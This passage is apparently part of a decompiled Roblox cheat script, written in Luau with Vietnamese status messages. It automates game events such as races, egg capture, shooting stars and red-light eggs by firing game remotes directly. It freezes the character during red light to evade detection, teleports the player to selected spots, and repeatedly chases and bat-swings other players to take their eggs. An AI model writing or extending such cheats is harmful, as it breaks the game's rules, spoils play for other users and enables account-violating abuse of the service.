					local flag2

					if v2 then
						flag2 = tbl18.Racing() or not tbl17.Want("AutoRace")
					else
						flag2 = flag
					end

					return flag2
				end,
			})

			local v2 = v
			local now = os.clock()
			local v3

			while true do
				if not tbl17.Want("AutoRace") then
					v3 = v2
					break
				end

				if tbl18.Open() then
					if tbl18.Racing() then
						v3 = v2
						break
					end

					if tbl18.Tried == v2 then
						v3 = v2
						break
					end

					if os.clock() - now < 15 then
						local v4 = tbl6.Root()

						if v4 then
							tbl18.Touch(world, v4)
						end

						tbl17.Status("AutoRace", "Đang vào đường đua")
						task.wait(0.3)
						continue
					end

					v3 = v2
					break
				end

				v3 = v2
				break
			end

			if tbl18.Racing() then
				tbl17.Status("AutoRace", "Đã vào đường đua")
				return
			end
			tbl18.Tried = v3
			tbl17.Status("AutoRace", "Không vào được lượt này, chờ lượt sau")
			return
		end

		tbl18.Tried = v
		tbl17.Status("AutoRace", "Chưa đủ sức mạnh tốc độ để đua")
		return
	end

	tbl18.Tried = v
	tbl17.Status("AutoRace", "Chưa thấy cổng đua")
end

tbl18.Enter = function()
	local hollowTried = tostring(Workspace:GetAttribute("TheHollowJoinEndsAt") or "")

	if tbl17.Prepare() then
		tbl17.Real()
		tbl17.Status("AutoHollow", "Đang vào The Hollow")
		local AskEnter, v, v2 = tbl3.Invoke("RF/TheHollow/AskEnter", 6)
		local now = os.clock()

		while AskEnter do
			local v3 = AskEnter
			local v4 = v
			local v5 = v2
			local v6 = now
			local v7 = v3

			if v4 == false then
				local v8 = v4
				local v9 = v5
				AskEnter = v7
				v = v8
				v2 = v9
				break
			else
				local v8 = v4
				AskEnter = v7
				local v9 = v8

				if tbl18.Racing() then
					local v10 = v5
					v = v9
					v2 = v10
					break
				else
					local v10 = v9
					now = v6
					v2 = v5
					v = v10
					if os.clock() - now < 6 then
						task.wait(0.2)
						continue
					end
				end
			end

			break
		end

		tbl18.HollowTried = hollowTried

		if tbl18.Racing() then
			tbl18.Hollow = true
			tbl17.Status("AutoHollow", "Đã vào The Hollow")
			return
		end

		local v3 = AskEnter
		local v4 = v
		local v5 = v2

		if v3 and v4 ~= nil and v4 ~= false then
			tbl17.Status("AutoHollow", "Đã đăng ký The Hollow, chờ xuất phát")
			return
		end

		local status = tbl17.Status
		local v6 = tostring
		local v7 = v5
		local v8, v9, str

		if v7 then
			v8 = status
			v9 = v6
			str = v7
		else
			local v10 = v4
			v8 = status
			v9 = v6
			str = v10 or "hết chỗ"
		end

		v8("AutoHollow", "Không vào được: " .. v9(str))
		return
	end
end

tbl18.Claim = function()
	local RaceRally = tbl4.Require("Data.RaceRally")
	local raceRally = tbl5.Get().RaceRally

	if RaceRally then
		if type(raceRally) ~= "table" then
			return
		end

		local n = tonumber(raceRally.Wins) or 0
		local v, tbl26

		if type(raceRally.Milestones) == "table" then
			local milestones = raceRally.Milestones

			if milestones then
				v = n
				tbl26 = milestones
			else
				v = n
				tbl26 = {}
			end
		else
			v = n
			tbl26 = {}
		end

		local v2 = pairs
		local milestones

		if type(RaceRally.Milestones) == "table" then
			milestones = RaceRally.Milestones or {}
		else
			milestones = {}
		end

		local v3, v4, v5 = v2(milestones)

		for k, v8 in v3, v4, v5 do
			if not tbl26[k] and type(v8) == "table" then
				local num = tonumber(v8.Wins)
				local huge, v9, v10, v11, v12

				if num then
					huge = num
				else
					huge = math.huge
				end

				if v >= huge then
					tbl3.Invoke("RF/RaceRally/AskClaimMilestone", 5, k)
					tbl2.Log("OK", "Race: nhận mốc " .. tostring(k))
					task.wait(0.5)
				end
			end
		end

		if type(RaceRally.Repeat) == "table" and v >= (tonumber(RaceRally.Repeat.After) or math.huge) then
			local invoke = tbl3.Invoke
			local repeatId = RaceRally.RepeatId
			local v8, str

			if repeatId then
				v8 = invoke
				str = repeatId
			else
				v8 = invoke
				str = "Repeat"
			end

			v8("RF/RaceRally/AskClaimMilestone", 5, str)
		end

		return
	end
end

tbl3.On("RE/Alerts/Raise", function(arg)
	local str

	if type(arg) == "table" then
		str = tostring(arg.Text or "")

		if not str then
			local v = tostring
			local str2 = arg or ""
			str = v(str2)
		end
	else
		str = tostring(arg or "")
	end

	if str:lower():find("already") then
		if not str:lower():find("rac") then
			return
		end

		tbl18.Tried = tbl18.Round()
		return
	end
end)

tbl17.Add("Đua xe", 88, "AutoRace", function()
	return tbl18.Want() and tbl18.Driving() and tbl6.Alive()
end, tbl18.Drive)

tbl17.Add("Vào đua", 87, "AutoRace", function()
	local AutoRace = tbl17.Want("AutoRace")

	if AutoRace then
		AutoRace = tbl18.Open()

		if AutoRace then
			local v = tbl18.Racing()
			local flag = not v

			if v then
				AutoRace = flag
			else
				AutoRace = tbl18.Tried ~= tbl18.Round()

				if AutoRace then
					local carrying = tbl11.Carrying
					local flag2 = not carrying

					if carrying then
						AutoRace = flag2
					else
						AutoRace = tbl6.Alive()
					end
				end
			end
		end
	end

	return AutoRace
end, tbl18.Join)

tbl17.Add("The Hollow", 87, "AutoHollow", function()
	local localPlayer = Players.LocalPlayer

	if not tbl17.Want("AutoHollow") then
		return false
	end

	if not tbl18.HollowOpen() then
		return false
	end

	if tbl18.Racing() then
		return false
	end

	if tbl18.HollowTried == tostring(Workspace:GetAttribute("TheHollowJoinEndsAt") or "") then
		return false
	end

	if localPlayer:GetAttribute("InHalloweenDimension") == true then
		return false
	end

	if localPlayer:GetAttribute("HalloweenCarrying") == true then
		return false
	end
	local carrying = tbl11.Carrying
	local flag = not carrying
	local v

	if carrying then
		v = flag
	else
		v = tbl6.Alive()
	end

	return v
end, tbl18.Enter)

tbl17.Chore("Race milestones", 60, function()
	return tbl.RaceClaim == true
end, tbl18.Claim)

tbl17.Red = function()
	return tbl.RedLightStop == true and Workspace:GetAttribute("RLGL_Light") == "Red"
end

tbl17.Freeze = function()
	local D, M = tbl6.Root(), tbl17.Frozen
	if if D then not tbl17.Red() else not D then
		if M and M.Parent then
			M.Anchored = false
		end
		tbl17.Frozen = nil
		return
	end
	if M == D then
		return
	elseif D.Anchored then
		return
	end
	D.AssemblyLinearVelocity = Vector3.new(0.0, 0.0, 0.0)
	D.AssemblyAngularVelocity = Vector3.new(0.0, 0.0, 0.0)
	D.Anchored = true
	tbl17.Frozen = D
end
tbl17.Before = tbl7.Hold

tbl7.Hold = function()
	if tbl17.Red() then
		return true
	end
	return tbl17.Before ~= nil and tbl17.Before() == true
end

tbl2.Loop(0.05, tbl17.Freeze)

tbl17.Stop = function()
	local frozen = tbl17.Frozen

	if frozen and frozen.Parent then
		frozen.Anchored = false
	end

	tbl17.Frozen = nil
	tbl17.Mech.Shield(false)
	tbl7.Hold = tbl17.Before
end

tbl17.RedEgg = function()
	local attribute = Workspace:GetAttribute("RLGL_EggPosition")
	local num = tonumber(Workspace:GetAttribute("RLGL_CarrierUserId"))
	local v, v2, v3 = pairs(tbl17.Eggs())
	local v4 = nil
	local n = 40

	for _, v7 in v, v2, v3 do
		local v8 = tbl17.EggAt(v7)
		local v9, flag, v10, v11, v12, v13

		if v8 then
			v9 = v8

			flag = typeof(attribute) == "Vector3"
		else
			v9 = v8
			flag = v8
		end

		local v14, v15, v16, v17, magnitude

		if flag then
			magnitude = (v9 - attribute).Magnitude
		else
			magnitude = flag
		end

		if not magnitude then
			magnitude = math.huge
		end

		if num and tonumber(v7.CarrierUserId) == num then
			return v7
		end

		if magnitude < n then
			v4 = v7
			n = magnitude
		end
	end

	return v4
end

tbl17.RedRun = function()
	local localPlayer = Players.LocalPlayer

	if tbl17.Prepare() then
		if not tbl17.Fast("RedLight") then
			tbl17.Real()
		end

		local v = tbl17.RedEgg()
		local num = tonumber(Workspace:GetAttribute("RLGL_CarrierUserId"))

		if v then
			local RedLight = tbl17.Fast("RedLight")

			if num == localPlayer.UserId then
				local v2 = v
				if RedLight then
					tbl17.DashHome(v2.Uid, "AutoRedLightEgg", "Trứng đèn đỏ")
					return
				end
				tbl17.Deliver(v2.Uid, "AutoRedLightEgg")
				return
			end

			local v2 = v
			local v3 = RedLight
			local playerByUserId = num and Players:GetPlayerByUserId(num)

			if playerByUserId then
				tbl17.Chase(playerByUserId, 20, function()
					return tbl17.Want("AutoRedLightEgg")
						and tonumber(Workspace:GetAttribute("RLGL_CarrierUserId")) == num
				end, "AutoRedLightEgg")

				return
			end

			local v4 = tbl17.EggAt(v2)

			if not v4 then
				return
			end

			local v5 = v3
			local v6 = v4
			local v7 = v5
			tbl17.Status("AutoRedLightEgg", "Đang tới trứng đèn đỏ")

			local function fn()
				return Workspace:GetAttribute("RLGL_CarrierUserId") ~= nil or not tbl17.Want("AutoRedLightEgg")
			end

			local v8

			if v7 then
				local v9 = fn
				local v10 = v6
				v8 = v7
				if not tbl17.Dash(v10 + Vector3.new(0, 4, 0), 15, v9) then
					return
				end
			else
				local v9 = v6
				v8 = v7
				if tbl7.GoTo(v9, tbl6.WalkSpeed(), { Slack = 3, Budget = 25, Abort = fn }) ~= "arrived" then
					return
				end
			end

			while tbl7.Paused() do
				task.wait(0.1)
			end

			tbl17.Status("AutoRedLightEgg", "Đang nhặt trứng")

			if not tbl17.Grab(v2.Uid, 3) then
				return
			end

			if v8 then
				tbl17.DashHome(v2.Uid, "AutoRedLightEgg", "Trứng đèn đỏ")
				return
			end
			tbl17.Deliver(v2.Uid, "AutoRedLightEgg")
			return
		end

		tbl17.Status("AutoRedLightEgg", "Chưa thấy trứng đèn đỏ")
		tbl17.Pause(3, "Đèn đỏ: chưa thấy trứng")
		return
	end
end

tbl17.Add("Trứng đèn đỏ", 75, "AutoRedLightEgg", function()
	return tbl17.Want("AutoRedLightEgg")
		and typeof(Workspace:GetAttribute("RLGL_EggPosition")) == "Vector3"
		and tbl6.Alive()
end, tbl17.RedRun, true)

tbl17.StarDrop = function(arg)
	if tbl17.Star.Current and tbl17.Star.Current.Id == arg then
		tbl17.Star.Current = nil
	end
end

tbl3.On("RE/ShootingStar/Fall", function(current)
	if type(current) == "table" then
		tbl17.Star.Current = current
		return
	end
end)

tbl3.On("RE/ShootingStar/Wander", function(arg, leg)
	local current = tbl17.Star.Current

	if current then
		if current.Id ~= arg then
			return
		end

		if type(leg) ~= "table" then
			return
		end

		current.Leg = leg
		return
	end
end)

tbl3.On("RE/ShootingStar/Claimed", tbl17.StarDrop)
tbl3.On("RE/ShootingStar/Expired", tbl17.StarDrop)

tbl17.StarAt = function(arg)
	local leg = arg.Leg
	local position

	if typeof(arg.Landing) == "CFrame" then
		position = arg.Landing.Position or arg.Landing
	else
		position = arg.Landing
	end

	local v

	if type(leg) == "table" then
		if typeof(leg.From) == "Vector3" then
			if typeof(leg.To) == "Vector3" then
				local n = tonumber(leg.StartAt) or 0
				local n2 = math.max((tonumber(leg.ArriveAt) or 0) - n, 0.01)
				return leg.From:Lerp(leg.To, math.clamp((Workspace:GetServerTimeNow() - n) / n2, 0, 1))
			end

			v = position
		else
			v = position
		end
	else
		v = position
	end

	if typeof(v) == "Vector3" then
		v = v or nil
	else
		v = nil
		return v
	end

	return v
end

tbl17.StarLive = function()
	local current = tbl17.Star.Current

	if not current then
		return false
	end

	if not (Workspace:GetServerTimeNow() > (tonumber(current.ExpiresAt) or math.huge)) then
		return tbl17.StarAt(current) ~= nil
	end

	tbl17.Star.Current = nil
	return false
end

tbl17.Follow = function(D, a)
	local j = os.clock()
	while true do
		local Y = tbl17.Star.Current == D
		if not (Y and os.clock() - j < a) then
			break
		end
		local j, Y = tbl6.Humanoid(), tbl17.StarAt(D)
		if j then
			if not Y then
				return false
			end
		else
			return false
		end
		j:MoveTo(Y)
		RunService.Heartbeat:Wait()
	end
	a = tbl17.Star.Current
	return a == D
end

tbl17.StarRun = function()
	local current = tbl17.Star.Current

	if current and tbl17.Prepare() then
		if Workspace:GetServerTimeNow() < (tonumber(current.LandAt) or 0) + 0.5 then
			tbl17.Status("AutoShootingStar", "Sao băng đang rơi, chờ chạm đất")
			task.wait(0.5)
			return
		end

		local v = tbl17.StarAt(current)

		if not v then
			return
		end

		tbl17.Status("AutoShootingStar", "Đang đuổi sao băng")

		if
			tbl7.GoTo(v, tbl6.WalkSpeed() * 1.2, {
				Slack = 6,
				Budget = 40,
				Abort = function()
					return tbl17.Star.Current ~= current or not tbl17.Want("AutoShootingStar")
				end,
			}) ~= "arrived"
		then
			return
		end

		if not tbl17.Follow(current, 0.4) then
			return
		end

		tbl17.Status("AutoShootingStar", "Đang bắt sao băng")
		tbl3.Fire("RE/ShootingStar/Hold", current.Id, true)

		if not tbl17.Follow(current, (tonumber(current.HoldSeconds) or 1.6) + 0.25) then
			return
		end

		tbl3.Fire("RE/ShootingStar/Catch", current.Id)
		tbl17.Follow(current, 1.5)

		if tbl17.Star.Current ~= current then
			tbl17.Status("AutoShootingStar", "Đã bắt được sao băng")
			tbl17.Alert("Sao băng", "Đã bắt được sao băng")
		end

		return
	end
end

tbl17.Add("Sao băng", 70, "AutoShootingStar", function()
	return tbl17.Want("AutoShootingStar") and tbl17.StarLive() and tbl6.Alive()
end, tbl17.StarRun)

tbl17.Capture.Live = function()
	return Workspace:GetAttribute("Event_CaptureTheEggGameplay") == true
		or Workspace:GetAttribute("Event_CaptureTheEgg") == true
end

tbl17.Capture.Uid = function()
	local attribute = Workspace:GetAttribute("Event_CaptureTheEggUid")

	if type(attribute) == "string" and attribute ~= "" then
		return attribute
	end

	local CaptureTheEgg = tbl4.Require("Data.CaptureTheEgg")
	local carryCategory

	if type(CaptureTheEgg) == "table" then
		carryCategory = CaptureTheEgg.CarryCategory or "Baby Aurora Dragon"
	else
		carryCategory = "Baby Aurora Dragon"
	end

	for _, v in pairs(tbl17.Eggs()) do
		if v.AssetCategory == carryCategory then
			return v.Uid
		end
	end

	return nil
end

tbl17.Capture.FarX = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Areas")
	local str = tostring(tbl.CapturePatrolB or "Light Dark"):gsub(" ", "")
	local v = world
	local v2, eggCarryBounds, v3

	if v then
		local v4 = world
		v2 = str
		local v5 = v4
		local v6 = v5
		eggCarryBounds = v5:FindFirstChild("EggCarryBounds")
		v3 = v6
	else
		local v4 = v
		v3 = world
		local v5 = str
		eggCarryBounds = v4
		v2 = v5
	end

	v3 = v3 and v3:FindFirstChild(v2)
	local bounds

	if eggCarryBounds then
		local v4 = eggCarryBounds:FindFirstChild(v2)

		if v4 then
			bounds = v4
		else
			bounds = v3
			bounds = bounds and bounds:FindFirstChild("Bounds")
		end
	else
		bounds = v3
		bounds = bounds and bounds:FindFirstChild("Bounds")
	end

	if bounds and bounds:IsA("BasePart") then
		return bounds.Position.X - bounds.Size.X / 2 + 50
	end

	return 6500
end

tbl17.Capture.SpawnX = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Areas")

	if world then
		world = world:FindFirstChild("CaptureTheEggSpawn") or world:FindFirstChild("AdminAbuseEggSpawn")
	end

	world = world and tbl17.Spot(world)
	local x

	if world then
		x = world.X or 1752
	else
		x = 1752
		return x
	end

	return x
end

tbl17.Capture.Reset = function()
	tbl17.Pulls.Capture = 0
	tbl17.Capture.Grabs = 0
	tbl17.Capture.Held = 0
end

tbl17.Capture.Instant = function()
	return tbl17.Fast("Capture")
end

tbl17.Capture.Knocked = function()
	return (tonumber(Players.LocalPlayer:GetAttribute("RagdollEndTime")) or 0) > Workspace:GetServerTimeNow()
end

tbl17.Capture.Jump = function(arg, arg2)
	if not tbl7.Swapped() then
		tbl7.Swap()
	end

	return tbl7.HoldAt(CFrame.new(arg), arg2)
end

tbl17.Capture.Near = function(arg, arg2)
	local v, v2, v3 = ipairs(Players:GetPlayers())

	for _, v6 in v, v2, v3 do
		local flag = v6 ~= Players.LocalPlayer
		local character, v7, v8, v9, v10

		if flag then
			character = v6.Character
		else
			character = flag
		end

		character = character and character:FindFirstChild("HumanoidRootPart")

		if character then
			if (character.Position - arg).Magnitude < arg2 then
				return character
			end

			continue
		end
	end

	return nil
end

tbl17.Capture.Guards = function()
	local world = Workspace:FindFirstChild("World")
	world = world and world:FindFirstChild("Areas")
	world = world and world:FindFirstChild("GuardAreas")
	local tbl26 = {}
	local v = ipairs
	local v2, v3, tbl27

	if world then
		local children = world:GetChildren()

		if children then
			v2 = tbl26
			v3 = v
			tbl27 = children
		else
			v2 = tbl26
			v3 = v
			tbl27 = {}
		end
	else
		v2 = tbl26
		v3 = v
		tbl27 = {}
	end

	local v4, v5, v6 = v3(tbl27)

	for _, v9 in v4, v5, v6 do
		local guard = v9:FindFirstChild("Guard")
		local humanoidRootPart, v10, v11, v12, v13

		if guard then
			humanoidRootPart = guard

			humanoidRootPart = humanoidRootPart:FindFirstChild("HumanoidRootPart") or humanoidRootPart
		else
			humanoidRootPart = guard
		end

		humanoidRootPart = humanoidRootPart and tbl17.Spot(humanoidRootPart)

		if humanoidRootPart then
			table.insert(v2, humanoidRootPart)
		end
	end

	return v2
end

tbl17.Capture.Score = function(arg, arg2)
	local huge = math.huge
	local v, v2, v3 = ipairs(Players:GetPlayers())

	for _, v6 in v, v2, v3 do
		local flag = v6 ~= Players.LocalPlayer
		local character, v7, v8, v9, v10

		if flag then
			character = v6.Character
		else
			character = flag
		end

		character = character and character:FindFirstChild("HumanoidRootPart")

		if character then
			huge = math.min(huge, (character.Position - arg).Magnitude)
		end
	end

	for _, v6 in ipairs(arg2) do
		huge = math.min(huge, ((v6 - arg) * Vector3.new(1, 0, 1)).Magnitude)
	end

	return huge
end

tbl17.Capture.Perch = function(arg, arg2)
	local capture = tbl17.Capture
	local v = capture.SpawnX()
	local n = math.max(capture.FarX(), v + 400)
	local v2 = tbl7.Lane(arg.Z)
	local v3, v4 = tbl7.Line()
	local clamp = math.clamp
	local num = tonumber(tbl.CaptureHoldHeight)
	local v5, v6, n2

	if num then
		v5 = v4
		v6 = clamp
		n2 = num
	else
		v5 = v4
		v6 = clamp
		n2 = 45
	end

	local v7 = v6(n2, 0, 300)
	local v8 = capture.Guards()
	local tbl26 = {}
	local n3 = 11
	local n4 = 1

	local n6 = -1 + n4
	local n7 = -1 + n4

	while true do
		local n8 = v + (n - v) * n7 / 11
		local v9 = tbl6.Ground(Vector3.new(n8, v5, v2))
		local v10, v11, v12, v13, v14, v15, v16, v17

		if v9 then
			local v18 = v7
			local v19 = n6
			local v20 = n3
			local v21 = n4

			v10 = tbl26
			v11 = n8
			v12 = v18
			v13 = v9
			v14 = v19
			v15 = v20
			v16 = v21
		else
			local v18 = v7
			local v19 = n6
			local v20 = n3
			local v21 = n4

			v10 = tbl26
			v11 = n8
			v12 = v18
			v13 = v5
			v14 = v19
			v15 = v20
			v16 = v21
		end

		local vector = Vector3.new(v11, v13 + v12, v2)
		table.insert(v10, { Spot = vector, Score = capture.Score(vector, v8) })
		local v18 = v10
		v7 = v12
		tbl26 = v18
		local v19 = v14
		n3 = v15
		n4 = v16

		local v20 = v19

		if v19 + n4 <= n3 then
			n6 = v19 + n4
			n7 = v20 + n4
			continue
		end

		break
	end

	table.sort(tbl26, function(arg3, arg4)
		return arg3.Score > arg4.Score
	end)

	return tbl26[arg2 % #tbl26 + 1].Spot
end

tbl17.Capture.Judge = function(arg, arg2)
	local v = tbl17.Egg(arg)
	local num = v and tonumber(v.CarrierUserId)

	if num and num > 0 then
		tbl17.Status("AutoCaptureEgg", "Bị người khác cướp trứng, đi cướp lại")
		return
	end

	v = v and tbl17.EggAt(v)

	if v and not ((v - arg2).Magnitude < 150) then
		tbl17.Pulled("Capture", "Cướp trứng")
		return
	end

	tbl17.Status("AutoCaptureEgg", "Rơi trứng, nhặt lại ngay")
end

tbl17.Capture.Keep = function(arg)
	local capture = tbl17.Capture
	local now = os.clock()
	local v = tbl6.Root()

	if v then
		local v2 = capture.Perch(v.Position, 0)
		local n = 0

		while tbl17.Want("AutoCaptureEgg") do
			if os.clock() - now < 50 then
				local v3 = v2
				local v4 = n
				local v5 = v3
				local v6 = tbl6.Root()

				if not v6 then
					return
				end

				local v7 = v4
				local v8 = v5
				local v9 = v7
				local userId = Players.LocalPlayer.UserId

				if tbl17.Carrier(arg) == userId then
					local v10, v11

					if capture.Near(v8, 130) then
						local v12 = v9
						local v13 = v6
						local n2 = v12 + 1
						v10 = n2
						v11 = capture.Perch(v13.Position, n2)
					else
						local v12 = v8
						v10 = v9
						v11 = v12
					end

					if tbl2.Every("CaptureHold", 1) then
						local v12 = v10
						v2 = v11
						n = v12
						tbl17.Status(
							"AutoCaptureEgg",
							string.format("Đang giữ trứng sự kiện · %ds", math.floor(os.clock() - now))
						)
					else
						local v12 = v10
						v2 = v11
						n = v12
					end

					capture.Jump(v2, 0.2)
					continue
				end

				capture.Held = capture.Held + os.clock() - now
				capture.Judge(arg, v6.Position)
				return
			end

			break
		end

		capture.Held = capture.Held + os.clock() - now
		return
	end
end

tbl17.Capture.Snatch = function(arg)
	local v = tbl17.Egg(arg)
	v = v and tbl17.EggAt(v)

	if not v then
		return false
	end

	tbl17.Status("AutoCaptureEgg", "Lao tới trứng sự kiện")
	tbl17.Capture.Jump(v + Vector3.new(0, 4, 0), 0.15)

	if not tbl17.Grab(arg, 2.5) then
		return false
	end

	local capture = tbl17.Capture
	capture.Grabs = capture.Grabs + 1
	return true
end

tbl17.Capture.Mug = function(arg, arg2)
	local capture = tbl17.Capture
	local now = os.clock()

	if tbl17.Tool(tbl17.IsBat) then
		while tbl17.Want("AutoCaptureEgg") do
			if os.clock() - now < 25 then
				local v = capture
				local v2 = now
				local v3 = v
				local character = arg.Character
				local v4, v5

				if character then
					local v6 = v2
					v4 = v3
					v5 = v6
					character = character:FindFirstChild("HumanoidRootPart")
				else
					local v6 = v2
					v4 = v3
					v5 = v6
				end

				if not character then
					return
				end

				local userId = arg.UserId

				if tbl17.Carrier(arg2) ~= userId then
					return
				end

				local v6 = v4
				local v7 = v5
				local v8 = v6
				if v8.Knocked() then
					return
				end
				local v9 = v7
				capture = v8
				now = v9

				if tbl2.Every("CaptureMug", 1) then
					tbl17.Status("AutoCaptureEgg", "Dí " .. arg.Name .. " để cướp trứng")
				end

				capture.Jump(character.Position - character.CFrame.LookVector * 7 + Vector3.new(0, 1, 0), 0.1)
				tbl17.Swing(arg)
				task.wait(0.12)
				continue
			end

			break
		end

		return
	end

	tbl17.Status("AutoCaptureEgg", "Cần một cây gậy để cướp lại trứng")
	tbl17.Pause(15, "Cướp trứng: cần gậy để cướp lại")
end

tbl17.Capture.Threat = function(arg)
	local v, v2, v3 = ipairs(Players:GetPlayers())

	for _, v6 in v, v2, v3 do
		local flag = v6 ~= Players.LocalPlayer
		local character, v7, v8, v9, v10

		if flag then
			character = v6.Character
		else
			character = flag
		end

		local tool, v11, v12, v13, v14

		if character then
			local v15 = character

			character = character:FindFirstChild("HumanoidRootPart")
			tool = v15
		else
			tool = character
		end

		tool = tool and tool:FindFirstChildOfClass("Tool")

		if character then
			if tool then
				if tool:GetAttribute("IsBat") == true then
					if (character.Position - arg.Position).Magnitude < 28 then
						return character
					end

					continue
				end

				continue
			end

			continue
		end
	end

	return nil
end

tbl17.Capture.Patrol = function(arg)
	local capture = tbl17.Capture
	local now = os.clock()
	local v, v2 = tbl7.Line()
	local n = 0
	local flag = true
	local flag2 = true

	while tbl17.Want("AutoCaptureEgg") do
		if flag2 then
			if os.clock() - now < 55 then
				local v3 = tbl6.Root()

				if not v3 then
					return
				end

				local v4 = capture.Threat(v3)
				local flag3

				if v4 then
					local n2 = (v3.Position - v4.Position) * Vector3.new(1, 0, 1)
					local n3 = v3.Position + (n2.Magnitude > 0.1 and n2.Unit or Vector3.new(0, 0, 1)) * 24
					tbl17.Status("AutoCaptureEgg", "Né người cầm gậy")
					tbl7.Run(
						Vector3.new(n3.X, v3.Position.Y, tbl7.Lane(n3.Z)),
						tbl6.WalkSpeed() * 1.2,
						{ Budget = 0.6, Slack = 3 }
					)
					flag3 = flag
				else
					local vector = Vector3.new(
						flag and capture.FarX() or math.max(capture.SpawnX(), tbl7.Line() + 30),
						v2,
						tbl7.Lane(v3.Position.Z)
					)
					tbl17.Status("AutoCaptureEgg", "Đang giữ trứng, chạy vòng né người khác")

					if tbl7.Run(vector, tbl6.WalkSpeed() * 0.95, { Budget = 2, Slack = 8 }) == "arrived" then
						flag3 = not flag
					else
						flag3 = flag
					end
				end

				if os.clock() - n > 0.5 then
					local userId = Players.LocalPlayer.UserId
					n = os.clock()
					flag = flag3
					flag2 = tbl17.Carrier(arg) == userId
				else
					flag = flag3
				end

				continue
			end

			break
		end

		break
	end
end

tbl17.Capture.Run = function()
	local capture = tbl17.Capture

	if tbl17.Prepare() then
		local v = capture.Uid()

		if not v then
			tbl17.Status("AutoCaptureEgg", "Chờ trứng sự kiện xuất hiện")
			tbl17.Pause(3, "Cướp trứng: chờ trứng xuất hiện")
			return
		end

		local seenAt = capture.SeenAt

		if os.clock() - seenAt > 30 then
			capture.Reset()
		end

		capture.SeenAt = os.clock()

		if capture.Knocked() then
			tbl17.Status("AutoCaptureEgg", "Bị hạ gục, chờ đứng dậy")
			task.wait(0.3)
			return
		end

		local v2 = tbl17.Carrier(v)

		if v2 == Players.LocalPlayer.UserId then
			tbl7.Swap()
			if capture.Instant() then
				capture.Keep(v)
				return
			end
			capture.Patrol(v)
			return
		end

		local playerByUserId = v2 and Players:GetPlayerByUserId(v2)

		if playerByUserId then
			local v3

			if capture.Instant() then
				if tbl.CaptureMug == true then
					capture.Mug(playerByUserId, v)
					return
				end
				v3 = playerByUserId
			else
				v3 = playerByUserId
			end

			tbl17.Chase(v3, 20, function()
				return tbl17.Want("AutoCaptureEgg") and tbl17.Carrier(v) == v2
			end, "AutoCaptureEgg")

			return
		end

		if capture.Instant() then
			if capture.Snatch(v) then
				tbl17.Status("AutoCaptureEgg", "Đã cầm trứng sự kiện")
			end

			return
		end

		local v3 = tbl17.Egg(v)
		v3 = v3 and tbl17.EggAt(v3)

		if not v3 then
			return
		end

		tbl7.Swap()
		tbl17.Status("AutoCaptureEgg", "Đang tới nhặt trứng sự kiện")

		if
			tbl7.GoTo(v3, math.clamp(tonumber(tbl.CaptureChaseSpeed) or 350, 50, 400), {
				Slack = 4,
				Budget = 40,
				Abort = function()
					return not tbl17.Want("AutoCaptureEgg")
				end,
			}) ~= "arrived"
		then
			return
		end

		if tbl17.Grab(v, 2) then
			tbl17.Status("AutoCaptureEgg", "Đã cầm trứng sự kiện")
		end

		return
	end
end

tbl17.Add("Cướp trứng", 77, "AutoCaptureEgg", function()
	return tbl17.Want("AutoCaptureEgg") and tbl17.Capture.Live() and tbl6.Alive()
end, tbl17.Capture.Run, true)

tbl17.Trex = { Rows = {}, Trampled = 0, FetchedAt = 0 }

tbl17.Trex.Module = function()
	local TrexRunHerd = tbl4.Require("Shared.Modules.TrexRunHerd")

	if type(TrexRunHerd) == "table" then
		TrexRunHerd = TrexRunHerd or nil
	else
		TrexRunHerd = nil
		return TrexRunHerd
	end

	return TrexRunHerd
end

tbl17.Trex.Attr = function(arg)
	local v = tbl17.Trex.Module()
	local str

	if v then
		if type(v.Attributes) == "table" then
			str = v.Attributes[arg] or "TrexRun_" .. arg
		else
			str = "TrexRun_" .. arg
			return Workspace:GetAttribute(str)
		end
	else
		str = "TrexRun_" .. arg
		return Workspace:GetAttribute(str)
	end

	return Workspace:GetAttribute(str)
end

tbl17.Trex.Live = function()
	return typeof(tbl17.Trex.Attr("EggPosition")) == "Vector3" and tbl17.Trex.Attr("Phase") ~= "Wait"
end

tbl17.Trex.Mine = function()
	local userId = Players.LocalPlayer.UserId
	return tonumber(tbl17.Trex.Attr("CarrierUserId")) == userId
end

tbl17.Trex.Egg = function()
	local EggPosition = tbl17.Trex.Attr("EggPosition")
	local num = tonumber(tbl17.Trex.Attr("CarrierUserId"))
	local v, v2, v3 = pairs(tbl17.Eggs())
	local v4 = nil
	local n = 40

	for _, v7 in v, v2, v3 do
		if num and tonumber(v7.CarrierUserId) == num then
			return v7
		end

		local v8 = tbl17.EggAt(v7)
		local v9, flag, v10, v11, v12, v13

		if v8 then
			v9 = v8

			flag = typeof(EggPosition) == "Vector3"
		else
			v9 = v8
			flag = v8
		end

		local v14, v15, v16, v17, magnitude

		if flag then
			magnitude = (v9 - EggPosition).Magnitude
		else
			magnitude = flag
		end

		if not magnitude then
			magnitude = math.huge
		end

		if magnitude < n then
			v4 = v7
			n = magnitude
		end
	end

	return v4
end

tbl17.Trex.Take = function(arg, arg2)
	if type(arg) == "table" then
		if arg2 then
			tbl17.Trex.Rows = {}
		end

		if type(arg.Depth) == "number" then
			table.insert(tbl17.Trex.Rows, arg)
			return
		end
		local v = pairs
		local rows = arg.Rows or arg.Waves or arg

		for _, row in v(rows) do
			if type(row) == "table" and type(row.Depth) == "number" then
				table.insert(tbl17.Trex.Rows, row)
			end
		end

		return
	end
end

tbl17.Trex.Mark = function(arg, arg2, arg3, arg4, arg5, arg6)
	local ok, result = pcall(arg.DepthAt, arg3, arg5)

	if ok then
		local v = result

		if type(v) ~= "number" then
			return
		end

		local n = v + (tonumber(arg3.Direction) or 0) * (tonumber(arg3.Speed) or 0) * 0.6

		if math.abs(v - arg4) > 45 and math.abs(n - arg4) > 45 then
			return
		end

		local v2 = pairs
		local lanes

		if type(arg3.Lanes) == "table" then
			lanes = arg3.Lanes or {}
		else
			lanes = {}
		end

		local v3, v4, v5 = v2(lanes)

		for k in v3, v4, v5 do
			local ok2, result2 = pcall(arg.TrexLateral, arg2, arg3, k)

			if ok2 then
				local v11 = result2

				if type(v11) == "number" then
					arg6[arg.LaneAt(arg2, v11)] = true
				end
			end
		end

		return
	end
end

tbl17.Trex.Blocked = function(arg, arg2, arg3)
	local serverTimeNow = Workspace:GetServerTimeNow()
	local tbl26 = {}
	local rows = {}
	local v, v2, v3 = ipairs(tbl17.Trex.Rows)

